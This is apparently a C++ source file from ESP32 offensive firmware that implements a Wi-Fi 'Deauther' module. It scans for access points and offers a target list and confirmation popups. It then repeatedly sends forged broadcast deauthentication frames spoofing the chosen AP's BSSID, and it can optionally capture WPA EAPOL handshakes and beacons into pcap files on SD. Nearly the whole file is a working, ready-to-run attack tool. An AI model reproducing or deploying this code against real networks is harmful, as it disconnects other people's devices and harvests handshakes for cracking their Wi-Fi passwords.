#pragma once
// Deauther - FAITHFUL port of V1 pickNetworkForDeauth() + deauthAttack().
// Pixel-exact screens (target list like showWifiList, confirm popups, the red
// "Stop" attack screen with SSID/MAC/Channel/Deauth-sent/Delay), the full flow
// (scan -> pick -> confirm -> optional EAPOL sniff -> attack with delay adjust),
// and EAPOL handshake capture to SD (/evil/handshakes/HS_<ap>.pcap) via Storage.
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_task_wdt.h>
#include "../../core/sd_card.h"
#include <set>
#include <vector>
#include "../../core/board.h"      // boardLedBlink (V1 NeoPixel deauth/EAPOL cues)
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/netstore.h"   // shared scan buffer (V1 storeScanResults parity)
#include "../../core/theme.h"
#include "../../core/layout.h"     // responsive layout helpers (lay::)
#include "../../core/wifi_raw.h"   // ieee80211_raw_frame_sanity_check (shared)
#include "../../core/marquee.h"    // shared focused-row SSID marquee (unified AP-list scroll)
#include "../../core/wifi_bands.h" // dual-band: scan + deauth a 5GHz target AP on the C5 Mini

namespace evil {
namespace deauth_detail {

// V1 global deauth frame (deauth_frame[26]); src at [10], bssid at [16].
static uint8_t g_frame[26] = {
    0xc0, 0x00, 0x3a, 0x01,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,   // receiver (broadcast)
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,   // source
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,   // bssid
    0xf0, 0xff, 0x02, 0x00
};

inline void setTarget(const uint8_t* bssid) {
  memcpy(&g_frame[10], bssid, 6);
  memcpy(&g_frame[16], bssid, 6);
}

// pcap structures (V1 ecrireEntetePCAP / enregistrerDansFichierPCAP).
struct __attribute__((packed)) PcapHdr {
  uint32_t magic = 0xa1b2c3d4; uint16_t vmaj = 2, vmin = 4;
  int32_t thiszone = 0; uint32_t sigfigs = 0, snaplen = 65535, network = 105;
};
struct __attribute__((packed)) PcapRec {
  uint32_t ts_sec, ts_usec, incl_len, orig_len;
};

static volatile uint32_t g_eapol = 0;   // EAPOL frames captured
static volatile uint32_t g_shakes = 0;  // distinct pcap files opened
static char g_pcapPath[52] = {0};

static bool isEapol(const wifi_promiscuous_pkt_t* p) {
  const uint8_t* d = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 24 + 8 + 4) return false;
  if (d[24]==0xAA&&d[25]==0xAA&&d[26]==0x03&&d[27]==0x00&&d[28]==0x00&&d[29]==0x00&&d[30]==0x88&&d[31]==0x8E) return true;
  if ((d[0]&0x0F)==0x08 && d[26]==0xAA&&d[27]==0xAA&&d[28]==0x03&&d[29]==0x00&&d[30]==0x00&&d[31]==0x00&&d[32]==0x88&&d[33]==0x8E) return true;
  return false;
}

// SPSC ring (mirrors the working hs_deauth_sniff.h HsCap). The promiscuous RX
// callback runs in the WiFi task and must NOT touch the SD: blocking SPI I/O
// (evilFS().open/write + vTaskDelay) from the driver task stalls it and the writes
// never land - THAT was the V2 "deauth works but EAPOL isn't captured" bug.
// The callback now only counts + copies the frame into this ring; the app task
// (attack() loop -> drainRing()) writes /evil/handshakes/*.pcap off the queue.
static constexpr uint8_t  CAPQ    = 8;
static constexpr uint16_t CAP_BUF = sizeof(wifi_pkt_rx_ctrl_t) + 400;
struct Cap { uint16_t total; uint8_t kind; uint8_t raw[CAP_BUF]; };  // kind 0=eapol 1=beacon
static Cap*             g_capQ    = nullptr;
static volatile uint8_t g_head    = 0, g_tail = 0;
static uint32_t         g_dropped = 0;

static void enqueue(const wifi_promiscuous_pkt_t* p, uint16_t len, uint8_t kind) {
  if (!g_capQ) return;
  uint8_t next = (g_head + 1) % CAPQ;
  if (next == g_tail) { g_dropped++; return; }     // ring full -> drop (count already done)
  Cap& c = g_capQ[g_head];
  uint16_t total = sizeof(wifi_pkt_rx_ctrl_t) + len;
  if (total > CAP_BUF) total = CAP_BUF;
  memcpy(c.raw, p, total);
  // memcpy clamps the stored payload to CAP_BUF; pin sig_len to what we actually stored so the pcap
  // writer never reads past c.raw (ordinary beacons exceed the buffer).
  uint16_t stored = total - (uint16_t)sizeof(wifi_pkt_rx_ctrl_t);
  if (kind == 1 && stored >= 4) stored -= 4;  // beacon: drop FCS (V1)
  ((wifi_promiscuous_pkt_t*)c.raw)->rx_ctrl.sig_len = stored;
  c.total = total; c.kind = kind;
  g_head = next;
}

// V1 registeredBeacons: one beacon per BSSID appended to its HS_<ap>.pcap so the
// handshake ships with beacon context. Keyed by the 6-byte AP MAC packed in u64.
static std::set<uint64_t> g_beaconSeen;

// App-task PCAP writer (drained from attack(), NEVER the WiFi callback). Uses
// the Storage facade (serialised SD access) like hs_deauth_sniff.h, not raw SD.
static void writePcap(const wifi_promiscuous_pkt_t* pk, bool beacon) {
  evilWdtFeed();
  const uint8_t* a1 = pk->payload + 4;
  const uint8_t* a2 = pk->payload + 10;
  const uint8_t* bssid = pk->payload + 16;
  const uint8_t* ap = (memcmp(a1, bssid, 6) == 0) ? a1 : a2;
  char path[52];
  snprintf(path, sizeof(path), "/evil/handshakes/HS_%02X%02X%02X%02X%02X%02X.pcap",
           ap[0], ap[1], ap[2], ap[3], ap[4], ap[5]);
  bool existed = storage().exists(path);
  if (beacon && !existed) return;                 // beacon: only into an EXISTING HS file (V1)
  if (beacon && existed) {                         // one beacon per BSSID (V1 registeredBeacons)
    uint64_t key = 0;
    for (int i = 0; i < 6; ++i) key = (key << 8) | ap[i];
    if (g_beaconSeen.count(key)) return;
    g_beaconSeen.insert(key);
  }
  fs::File f = storage().open(path, existed ? "a" : "w", true);
  if (!f) return;
  if (!beacon && !existed) { PcapHdr h; f.write((const uint8_t*)&h, sizeof(h)); g_shakes++; }
  PcapRec r; uint32_t ts = pk->rx_ctrl.timestamp;   // V1: hardware microseconds (rx_ctrl.timestamp)
  r.ts_sec = ts / 1000000; r.ts_usec = ts % 1000000;
  r.incl_len = r.orig_len = pk->rx_ctrl.sig_len;
  f.write((const uint8_t*)&r, sizeof(r));
  f.write(pk->payload, pk->rx_ctrl.sig_len);
  f.close();
  if (!beacon) strncpy(g_pcapPath, path, sizeof(g_pcapPath) - 1);
}

static void drainRing() {
  if (!g_capQ) return;
  // Bounded to one ring's worth per call: each frame does blocking SD exists()/write, and in a
  // beacon-dense area the RX cb refills the ring faster than it drains, so an unbounded loop never
  // returns to attack()/loop() and Stop (SELECT/BACK) goes dead. Draining <= CAPQ per pass fixes it.
  int guard = 0;
  while (g_tail != g_head && guard++ < CAPQ) {
    Cap& c = g_capQ[g_tail];
    writePcap((wifi_promiscuous_pkt_t*)c.raw, c.kind == 1);
    g_tail = (g_tail + 1) % CAPQ;
  }
}

static void sniffCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA && type != WIFI_PKT_MGMT) return;
  auto* p = (wifi_promiscuous_pkt_t*)buf;
  uint16_t len = p->rx_ctrl.sig_len;
  if (len < 24) return;
  if (isEapol(p)) {
    g_eapol++;
    // V1: NeoPixel GREEN ~250ms on EAPOL detect, throttled to ~1/sec (ino ~13143).
    static uint32_t s_lastEapolLed = 0; uint32_t nowMs = millis();
    if (nowMs - s_lastEapolLed >= 1000) { s_lastEapolLed = nowMs; boardLedBlink(0, 255, 0, 250); }
    enqueue(p, len, 0);                                  // defer SD write to the app task
  }
  // V1 also writes BEACON frames (mgmt subtype 0x08) into the matching HS file so
  // the handshake carries beacon context (FCS trimmed when drained, not here).
  uint16_t fc = (uint16_t)p->payload[0] | ((uint16_t)p->payload[1] << 8);
  if (((fc & 0x0C) >> 2) == 0x00 && ((fc & 0xF0) >> 4) == 0x08) enqueue(p, len, 1);
}

}  // namespace deauth_detail

class DeautherModule : public Module {
 public:
  const char* name() const override { return "Deauther"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 44; }

  bool enter(Context& ctx) override {
    ctx.display.beginBuffer(8);   // flicker-free live redraw (off-screen canvas)
    radio().acquire(Radio::WIFI);
    WiFi.disconnect();
    bands::ensureDualBand();   // C5 Mini: let the scan see 5GHz APs AND let set_channel() tune to a 5GHz target below
    // V1: "Scanning networks..." at (12, h/2), white
    ctx.display.clear(theme().menuBg);
    ctx.display.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(ctx.display));
    ctx.display.text(lay::px(ctx.display, 12), ctx.display.height() / 2, "Scanning networks...");
    ctx.display.flush();
    n_ = WiFi.scanNetworks();
    if (n_ < 0) n_ = 0; if (n_ > kMax) n_ = kMax;
    for (int i = 0; i < n_; ++i) {
      ssid_[i] = WiFi.SSID(i); rssi_[i] = WiFi.RSSI(i);
      chan_[i] = (uint8_t)WiFi.channel(i);
      locked_[i] = WiFi.encryptionType(i) != WIFI_AUTH_OPEN;
    }
    // V1 pickNetworkForDeauth -> storeScanResults(n): refresh the SHARED scan
    // buffer so Select Network / Evil Twin / Clone reuse this fresh scan.
    netStore().populateFromScan(n_);
    sel_ = 0;
    if (n_ == 0) { st_ = DONE; msg(ctx, "No networks found"); return true; }
    st_ = PICK; dirty_ = true;
    return true;
  }

  Tick loop(Context& ctx) override {
    switch (st_) {
      case DONE:  // V1 waitAndReturnToMenu auto-returns after 1500ms (or on a keypress)
        return (millis() - doneAt_ >= 1500 || ctx.nav == Nav::BACK || ctx.nav == Nav::SELECT)
                 ? Tick::DONE : Tick::CONTINUE;
      case PICK: return pick(ctx);
      case CONF_ATTACK:   // 'y'/'n' on keyboard; SELECT=Yes / BACK=No so keyboard-less boards answer at the nav floor
        if (ctx.key == 'y' || ctx.nav == Nav::SELECT) { st_ = CONF_EAPOL; drawPopup(ctx, "   Do you want to sniff\n          EAPOL ?"); }
        else if (ctx.key == 'n' || ctx.nav == Nav::BACK) return Tick::DONE;
        return Tick::CONTINUE;
      case CONF_EAPOL:    // SELECT=Yes(sniff EAPOL); 'n' (in PICKSET) = no. Both answers start the deauth,
                          // so BACK must never be "no" (that would fire an attack); per the accessibility
                          // rule it cancels back to the list instead of being a dead no-op (keyboard-less exit).
        if (ctx.key == 'y' || ctx.nav == Nav::SELECT) { eapol_ = true;  startAttack(ctx); }
        else if (ctx.key == 'n') { eapol_ = false; startAttack(ctx); }
        else if (ctx.nav == Nav::BACK) { st_ = PICK; dirty_ = true; }
        return Tick::CONTINUE;
      case ATTACK: return attack(ctx);
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    ctx.display.endBuffer();
    (void)ctx;
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    esp_wifi_set_promiscuous(false);
    deauth_detail::drainRing();          // flush any frames still queued
    // Null the ring pointer BEFORE free so any RX callback dispatched after this
    // bails at its `if (!g_capQ) return;` guard, and hold a short settle delay so an
    // in-flight enqueue() that already passed that guard finishes touching the buffer
    // before it is released (matches hs_deauth_sniff.h teardown) -> no UAF.
    deauth_detail::Cap* capTmp = deauth_detail::g_capQ;
    deauth_detail::g_capQ = nullptr;
    if (capTmp) { delay(10); free(capTmp); }
    WiFi.scanDelete();
    radio().release();
  }

 private:
  enum State { PICK, CONF_ATTACK, CONF_EAPOL, ATTACK, DONE };
  static constexpr int kMax = 30;
  static constexpr int ROW_H = 13, LEFT_PAD = 2, ICON_W = 28, SCROLL_W = 4;

  // ---------- target picker (faithful showWifiList) ----------
  Tick pick(Context& ctx) {
    switch (ctx.nav) {
      case Nav::BACK:   return Tick::DONE;
      case Nav::UP:     sel_ = (sel_ - 1 + n_) % n_; dirty_ = true; break;
      case Nav::DOWN:   sel_ = (sel_ + 1) % n_;      dirty_ = true; break;
      case Nav::SELECT:
        // V1 deauthAttack creates /evil/handshakes up-front (before any popup,
        // regardless of the EAPOL choice) and ABORTS the whole attack if it fails.
        evilFS().mkdir("/evil");
        if (!evilFS().exists("/evil/handshakes") && !evilFS().mkdir("/evil/handshakes")) {
          st_ = DONE; msg(ctx, "Fail to create /handshakes folder"); return Tick::CONTINUE;
        }
        st_ = CONF_ATTACK; drawPopup(ctx, "      Deauth attack on:\n      " + ssid_[sel_]); return Tick::CONTINUE;
      default: break;
    }
    if (dirty_) { drawList(ctx); dirty_ = false; }
    else if (mq_.advance(ctx.display, focW_, focSz_)) dirty_ = true;   // scroll the focused SSID via a normal redraw
    return Tick::CONTINUE;
  }

  void drawRssiBars(Display& d, int x, int y, int32_t rssi, Color fg) {
    int lvl = rssi > -65 ? 4 : rssi > -75 ? 3 : rssi > -85 ? 2 : rssi > -95 ? 1 : 0;
    const int bw = lay::px(d, 2), gap = lay::px(d, 1), h0 = lay::px(d, 3);
    for (int i = 0; i < 4; ++i) {
      int h = h0 + i * lay::px(d, 2), bx = x + i * (bw + gap), by = y + (lay::px(d, ROW_H) - lay::px(d, 2)) - h;
      lay::signalBar(d, bx, by, bw, h, i < lvl, color::White, fg);
    }
  }
  void drawLockIcon(Display& d, int x, int y, bool locked, Color fg) {
    if (!locked) return;
    const Color c = lay::rowInk(color::White, fg);
    d.drawRoundRect(x, y + lay::px(d, 2), lay::px(d, 8), lay::px(d, 6), lay::px(d, 1), c);
    d.drawLine(x + lay::px(d, 2), y + lay::px(d, 2), x + lay::px(d, 2), y, c);
    d.drawLine(x + lay::px(d, 5), y + lay::px(d, 2), x + lay::px(d, 5), y, c);
    d.drawLine(x + lay::px(d, 2), y, x + lay::px(d, 5), y, c);
  }
  String trunc(Display& d, String s, int maxW) {
    if (maxW <= 0) return String("");
    if (d.textWidth(s.c_str()) <= maxW) return s;
    String e = "...";
    while (s.length() && d.textWidth((s + e).c_str()) > maxW) s.remove(s.length() - 1);
    return s + e;
  }
  void drawScroll(Display& d, int start, int vis, int tot) {
    int H = d.height(), x = d.width() - lay::px(d, SCROLL_W);
    d.fillRect(x, 0, lay::px(d, SCROLL_W), H, theme().menuBg);
    if (tot <= vis) return;
    int th = (H * vis) / tot; if (th < lay::px(d, 8)) th = lay::px(d, 8);
    int ms = tot - vis; if (ms < 1) ms = 1;
    d.fillRect(x + lay::px(d, 1), (H - th) * start / ms, lay::px(d, SCROLL_W) - lay::px(d, 2), th, color::White);
  }
  void drawList(Context& ctx) {
    Display& d = ctx.display;
    const int listW = d.width() - lay::px(d, SCROLL_W), listH = d.height(), rows = listH / lay::px(d, ROW_H);
    int start = sel_ - rows / 2; if (start < 0) start = 0;
    int mx = n_ - rows; if (mx < 0) mx = 0; if (start > mx) start = mx;
    d.fillRect(0, 0, listW, listH, theme().menuBg);
    for (int r = 0; r < rows; ++r) {
      int i = start + r; if (i >= n_) break;
      int y = r * lay::px(d, ROW_H); bool foc = (i == sel_);
      Color fg = foc ? theme().menuTextFocus : theme().menuTextUnfoc, bg = foc ? theme().menuSelBg : theme().menuBg;
      if (foc) d.fillRect(0, y, listW, lay::px(d, ROW_H), theme().menuSelBg);
      char meta[24]; snprintf(meta, sizeof(meta), "ch%d %ddBm", chan_[i] ? chan_[i] : 0, (int)rssi_[i]);
      d.setText(fg, bg, lay::body(d));
      int metaW = d.textWidth(meta), metaX = listW - metaW - lay::px(d, 2);
      if (metaX < lay::px(d, LEFT_PAD) + lay::px(d, ICON_W) + lay::px(d, 6)) metaX = lay::px(d, LEFT_PAD) + lay::px(d, ICON_W) + lay::px(d, 6);
      drawRssiBars(d, lay::px(d, LEFT_PAD), y, rssi_[i], fg);
      drawLockIcon(d, lay::px(d, LEFT_PAD) + lay::px(d, 12), y + lay::px(d, 1), locked_[i], fg);
      int textX = lay::px(d, LEFT_PAD) + lay::px(d, ICON_W), maxTW = metaX - textX - lay::px(d, 2); if (maxTW < 0) maxTW = 0;
      float ssidSz = 1.3f * lay::scale(d);
      if (foc) {   // scroll the focused SSID when it overflows (unified AP-list marquee)
        mq_.setFocus((uint32_t)i, ssid_[i].c_str());
        char vbuf[64]; mq_.visible(d, vbuf, sizeof vbuf, maxTW, ssidSz);
        d.setText(fg, bg, ssidSz);
        d.text(textX, y + lay::px(d, 1), vbuf);
        focW_ = maxTW; focSz_ = ssidSz;
      } else {
        d.setText(fg, bg, ssidSz);
        d.text(textX, y + lay::px(d, 1), trunc(d, ssid_[i], maxTW).c_str());
      }
      d.setText(fg, bg, lay::body(d));
      d.text(metaX, y + lay::px(d, 1), meta);
    }
    drawScroll(d, start, rows, n_);
    d.flush();
  }

  // ---------- confirm popup (faithful) ----------
  void drawPopup(Context& ctx, const String& message) {
    Display& d = ctx.display;
    d.clear(color::Black);                                  // V1 confirmPopup: M5.Display.clear() (black)
    d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));   // V1: menuTextUnFocusedColor on TFT_BLACK
    int w = (int)message.length() * lay::px(d, 9);
    int sx = (d.width() - w) / 2; if (sx < 0) sx = 0;
    d.text(sx, d.height() / 2, message.c_str());
    d.setText(color::Green, color::Black, lay::title(d)); d.text(lay::px(d, 60), d.height() - lay::px(d, 25), "Y");
    d.setText(color::Red, color::Black, lay::title(d));   d.text(d.width() - lay::px(d, 60), d.height() - lay::px(d, 25), "N");
    d.flush();
  }

  // ---------- attack ----------
  void startAttack(Context& ctx) {
    uint8_t* bssid = WiFi.BSSID(sel_);
    channel_ = chan_[sel_];
    if (bssid) deauth_detail::setTarget(bssid);
    // promiscuous for EAPOL sniff (V1 reinits the wifi driver; here the arbiter
    // already has STA, we just toggle promiscuous)
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(eapol_ ? deauth_detail::sniffCb : nullptr);
    if (eapol_) {
      evilFS().mkdir("/evil");                   // V1 ensures /evil/handshakes exists
      evilFS().mkdir("/evil/handshakes");
      // V1 deauthAttack does NOT reset nombreDeEAPOL/nombreDeHandshakes; they
      // accumulate across attack sessions within a boot.
      deauth_detail::g_beaconSeen.clear();
      deauth_detail::g_head = deauth_detail::g_tail = 0;
      deauth_detail::g_dropped = 0;
      if (!deauth_detail::g_capQ)          // deferred-write ring (freed in exit())
        deauth_detail::g_capQ = (deauth_detail::Cap*)malloc(sizeof(deauth_detail::Cap) * deauth_detail::CAPQ);
      esp_wifi_set_promiscuous(true);
    }
    esp_wifi_set_channel(channel_, WIFI_SECOND_CHAN_NONE);
    if (bssid) snprintf(mac_, sizeof(mac_), "%02X:%02X:%02X:%02X:%02X:%02X",
                        bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5]);
    delay_ = 500; count_ = 0; lastTx_ = 0;
    st_ = ATTACK;
    drawAttackStatic(ctx);
    drawAttackLive(ctx);
  }

  void drawAttackStatic(Context& ctx) {
    Display& d = ctx.display;
    d.clear(color::Black);
    d.fillRect(0, d.height() - lay::px(d, 30), d.width(), lay::px(d, 30), color::Red);   // Stop bar
    d.setText(color::White, color::Red, lay::title(d));
    d.text(d.width() / 2 - lay::px(d, 24), d.height() - lay::px(d, 16), "Stop");
    d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));   // V1: menuTextUnFocusedColor on TFT_BLACK
    d.text(lay::px(d, 10), lay::px(d, 20), (String("SSID: ") + ssid_[sel_]).c_str());
    d.text(lay::px(d, 10), lay::px(d, 34), (String("MAC: ") + mac_).c_str());
    d.text(lay::px(d, 10), lay::px(d, 48), (String("Channel : ") + String(channel_)).c_str());
    d.text(lay::px(d, 10), lay::px(d, 62), "Deauth sent: ");
    d.flush();
  }
  void drawAttackLive(Context& ctx) {
    Display& d = ctx.display;
    d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));   // V1: menuTextUnFocusedColor on TFT_BLACK
    d.fillRect(lay::rx(d, 132), lay::px(d, 62), d.width() - lay::rx(d, 132) - lay::px(d, SCROLL_W), lay::px(d, 14), color::Black);
    d.text(lay::rx(d, 132), lay::px(d, 62), String(count_).c_str());
    char l[28]; snprintf(l, sizeof(l), "Delay: %dms    ", delay_);
    d.fillRect(lay::px(d, 10), lay::px(d, 76), lay::px(d, 160), lay::px(d, 14), color::Black);
    d.text(lay::px(d, 10), lay::px(d, 76), l);
    // V1 draws two counters top-right (only once an EAPOL is captured):
    //   H:<handshakes> at (w-36,0), E:<eapol> at (w-36/-48/-60,12) as E grows.
    // V1 refreshes the on-screen H:/E: counters at most once per 1000ms
    // (eapolDisplayDelay, inside the EAPOL sniffer callback).
    if (eapol_ && (deauth_detail::g_eapol > 0 || deauth_detail::g_shakes > 0)
        && millis() - lastCounterMs_ >= 1000) {
      lastCounterMs_ = millis();
      d.fillRect(d.width() - lay::px(d, 60), 0, lay::px(d, 60), lay::px(d, 24), color::Black);
      d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));
      char h[16]; snprintf(h, sizeof(h), "H:%lu", (unsigned long)deauth_detail::g_shakes);
      d.text(d.width() - lay::px(d, 36), 0, h);
      int ex = (deauth_detail::g_eapol < 99)  ? d.width() - lay::px(d, 36)
             : (deauth_detail::g_eapol < 999) ? d.width() - lay::px(d, 48)
                                              : d.width() - lay::px(d, 60);
      char e[16]; snprintf(e, sizeof(e), "E:%lu", (unsigned long)deauth_detail::g_eapol);
      d.text(ex, lay::px(d, 12), e);
    }
    d.flush();
  }

  Tick attack(Context& ctx) {
    if (ctx.nav == Nav::SELECT || ctx.nav == Nav::BACK) return Tick::DONE;
    if (eapol_) deauth_detail::drainRing();   // #23: write captured handshakes from the app task
    // Attack-pace adjust: LEFT/RIGHT on devices that have them, plus UP/DOWN so the 2-button
    // StickS3 (no LEFT/RIGHT; SELECT/BACK stop the attack) can still tune it. DOWN wraps 100->3000
    // so StickS3, which has no UP, still reaches the whole range.
    if (ctx.nav == Nav::LEFT  || ctx.nav == Nav::DOWN) { delay_ = (delay_ <= 100) ? 3000 : delay_ - 100; drawAttackLive(ctx); }
    if (ctx.nav == Nav::RIGHT || ctx.nav == Nav::UP)   { delay_ = delay_ + 100 > 3000 ? 3000 : delay_ + 100; drawAttackLive(ctx); }
    uint32_t now = millis();
    if (now - lastTx_ >= (uint32_t)delay_) {
      lastTx_ = now;
      esp_wifi_80211_tx(WIFI_IF_STA, deauth_detail::g_frame, sizeof(deauth_detail::g_frame), false);
      count_++;
      // V1: NeoPixel RED ~25ms on every deauth packet sent (ino ~13063).
      boardLedBlink(255, 0, 0, 25);
      drawAttackLive(ctx);
    }
    return Tick::CONTINUE;
  }

  void msg(Context& ctx, const char* m) {
    drawStatusFull(ctx, m);
    doneAt_ = millis();   // V1 waitAndReturnToMenu: hold 1500ms then return to menu
  }
  // V1 waitAndReturnToMenu: word-wrap the message (charWidth 10) and center it
  // horizontally and vertically (12px line pitch, text size 1.5).
  void drawStatusFull(Context& ctx, const char* m) {
    Display& d = ctx.display;
    d.clear(theme().menuBg);
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    const int charWidth = lay::px(d, 10);
    int maxCharsPerLine = d.width() / charWidth; if (maxCharsPerLine < 1) maxCharsPerLine = 1;
    String msgS(m);
    std::vector<String> lines;
    String cur = "";
    for (int i = 0; i < (int)msgS.length(); ++i) {
      char c = msgS.charAt(i);
      if (c == ' ' && (int)cur.length() >= maxCharsPerLine) { lines.push_back(cur); cur = ""; }
      cur += c;
      if ((int)cur.length() >= maxCharsPerLine) {
        int ls = cur.lastIndexOf(' ');
        if (ls != -1) { lines.push_back(cur.substring(0, ls)); cur = cur.substring(ls + 1); }
        else          { lines.push_back(cur); cur = ""; }
      }
    }
    if (cur.length() > 0) lines.push_back(cur);
    int totalH = (int)lines.size() * lay::px(d, 12);
    int startY = (d.height() - totalH) / 2; if (startY < 0) startY = 0;
    for (int i = 0; i < (int)lines.size(); ++i) {
      int lineW = d.textWidth(lines[i].c_str());
      int startX = (d.width() - lineW) / 2; if (startX < 0) startX = 0;
      d.text(startX, startY + i * lay::px(d, 12), lines[i].c_str());
    }
    d.flush();
  }

  State   st_ = PICK;
  int     n_ = 0, sel_ = 0;
  bool    dirty_ = true, eapol_ = false;
  Marquee mq_;                 // focused-SSID scroll (shared AP-list marquee)
  int     focW_ = 0; float focSz_ = 1.0f;
  int     channel_ = 1, delay_ = 500;
  uint32_t count_ = 0, lastTx_ = 0, doneAt_ = 0, lastCounterMs_ = 0;
  char    mac_[20] = {0};
  String  ssid_[kMax];
  int32_t rssi_[kMax];
  uint8_t chan_[kMax];
  bool    locked_[kMax];
};

}  // namespace evil
